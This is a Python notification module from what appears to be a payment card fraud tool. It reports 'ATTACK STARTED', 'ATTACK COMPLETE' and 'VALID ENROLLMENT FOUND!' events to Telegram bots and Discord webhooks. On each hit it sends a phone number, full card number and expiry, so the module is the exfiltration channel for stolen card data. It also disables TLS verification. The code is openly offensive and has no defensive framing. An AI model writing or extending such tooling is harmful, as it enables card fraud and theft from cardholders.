import aiohttp
import asyncio
import threading
from typing import Optional
from .config import TELEGRAM_BOTS, DISCORD_WEBHOOKS
from .utils import StaticResolver

# Global session with StaticResolver for notifications
_notif_session = None

async def _get_notif_session():
    global _notif_session
    if _notif_session is None or _notif_session.closed:
        connector = aiohttp.TCPConnector(ssl=False, resolver=StaticResolver())
        _notif_session = aiohttp.ClientSession(connector=connector, timeout=aiohttp.ClientTimeout(total=15))
    return _notif_session

async def send_telegram(token: str, chat_id: str, message: str) -> bool:
    """Send message via Telegram Bot API."""
    if not token or not chat_id: return False
    session = await _get_notif_session()
    try:
        url = f"https://api.telegram.org/bot{token}/sendMessage"
        data = {"chat_id": chat_id, "text": message, "parse_mode": "HTML"}
        async with session.post(url, data=data) as r:
            return r.status == 200
    except Exception: return False

async def send_discord(webhook_url: str, message: str) -> bool:
    """Send message via Discord webhook."""
    if not webhook_url: return False
    session = await _get_notif_session()
    try:
        data = {"content": message}
        async with session.post(webhook_url, json=data) as r:
            return r.status in (200, 204)
    except Exception: return False

def notify_start(total_cards: int, concurrency: int, wait: bool = False):
    """Notify that the attack has started."""
    msg_tg = (
        f"🚀 <b>ATTACK STARTED</b>\n"
        f"━━━━━━━━━━━━━━━━\n"
        f"💳 <b>Total Cards:</b> <code>{total_cards}</code>\n"
        f"⚙️ <b>Concurrency:</b> <code>{concurrency}</code>\n"
        f"━━━━━━━━━━━━━━━━"
    )
    msg_discord = (
        f"🚀 **ATTACK STARTED**\n"
        f"━━━━━━━━━━━━━━━━\n"
        f"💳 **Total Cards:** `{total_cards}`\n"
        f"⚙️ **Concurrency:** `{concurrency}`\n"
        f"━━━━━━━━━━━━━━━━"
    )
    _run_async_notifier(msg_tg, msg_discord, wait=wait)

def notify_hit(phone: str, card: str, expiry: str, combinations: int, elapsed: float, extra: str = "", wait: bool = False):
    """Send a hit notification with detailed stats."""
    tg_msg = (
        f"🎯 <b>VALID ENROLLMENT FOUND!</b>\n"
        f"━━━━━━━━━━━━━━━━\n"
        f"📱 <b>Phone:</b>  <code>{phone}</code>\n"
        f"💳 <b>Card:</b>   <code>{card}</code>\n"
        f"📅 <b>Expiry:</b> <code>{expiry}</code>\n"
        f"📦 <b>Tries:</b>  <code>{combinations:,}</code>\n"
        f"⏱️ <b>Time:</b>   <code>{elapsed:.1f}s</code>\n"
        f"━━━━━━━━━━━━━━━━\n"
    )
    if extra: tg_msg += f"📋 <b>Info:</b> <code>{extra}</code>\n"

    discord_msg = (
        f"🎯 **VALID ENROLLMENT FOUND!**\n"
        f"━━━━━━━━━━━━━━━━\n"
        f"📱 **Phone:**  `{phone}`\n"
        f"💳 **Card:**   `{card}`\n"
        f"📅 **Expiry:** `{expiry}`\n"
        f"📦 **Tries:**  `{combinations:,}`\n"
        f"⏱️ **Time:**   `{elapsed:.1f}s`\n"
        f"━━━━━━━━━━━━━━━━\n"
    )
    if extra: discord_msg += f"📋 **Info:** `{extra}`\n"

    _run_async_notifier(tg_msg, discord_msg, wait=wait)

def notify_end(total_hits: int, elapsed_total: float, total_req: int, wait: bool = True):
    """Notify that all cards have been processed."""
    hours, rem = divmod(int(elapsed_total), 3600)
    minutes, seconds = divmod(rem, 60)
    time_str = f"{hours}h {minutes}m {seconds}s" if hours > 0 else f"{minutes}m {seconds}s"

    msg_tg = f"🏁 <b>ATTACK COMPLETE</b>\n━━━━━━━━━━━━━━━━\n✅ <b>Total Hits:</b> <code>{total_hits}</code>\n📊 <b>Total Req:</b>  <code>{total_req:,}</code>\n⏱️ <b>Total Time:</b> <code>{time_str}</code>\n━━━━━━━━━━━━━━━━"
    msg_discord = f"🏁 **ATTACK COMPLETE**\n━━━━━━━━━━━━━━━━\n✅ **Total Hits:** `{total_hits}`\n📊 **Total Req:** `{total_req:,}`\n⏱️ **Total Time:** `{time_str}`\n━━━━━━━━━━━━━━━━"
    _run_async_notifier(msg_tg, msg_discord, wait=wait)

def _run_async_notifier(tg_msg: str, discord_msg: str, wait: bool = False):
    """Helper to run async notification tasks."""
    async def _task():
        tasks = []
        for bot in TELEGRAM_BOTS:
            if bot.get("token") and bot.get("chat_id"):
                tasks.append(send_telegram(bot["token"], bot["chat_id"], tg_msg))
        for webhook in DISCORD_WEBHOOKS:
            if webhook:
                tasks.append(send_discord(webhook, discord_msg))
        if tasks: await asyncio.gather(*tasks)

    try:
        loop = asyncio.get_event_loop()
        if loop.is_running():
            asyncio.create_task(_task())
            if wait:
                # This is tricky in a running loop, but hits don't usually wait
                pass
        else:
            loop.run_until_complete(_task())
    except Exception:
        # Fallback to threading if no loop
        threading.Thread(target=lambda: asyncio.run(_task()), daemon=True).start()
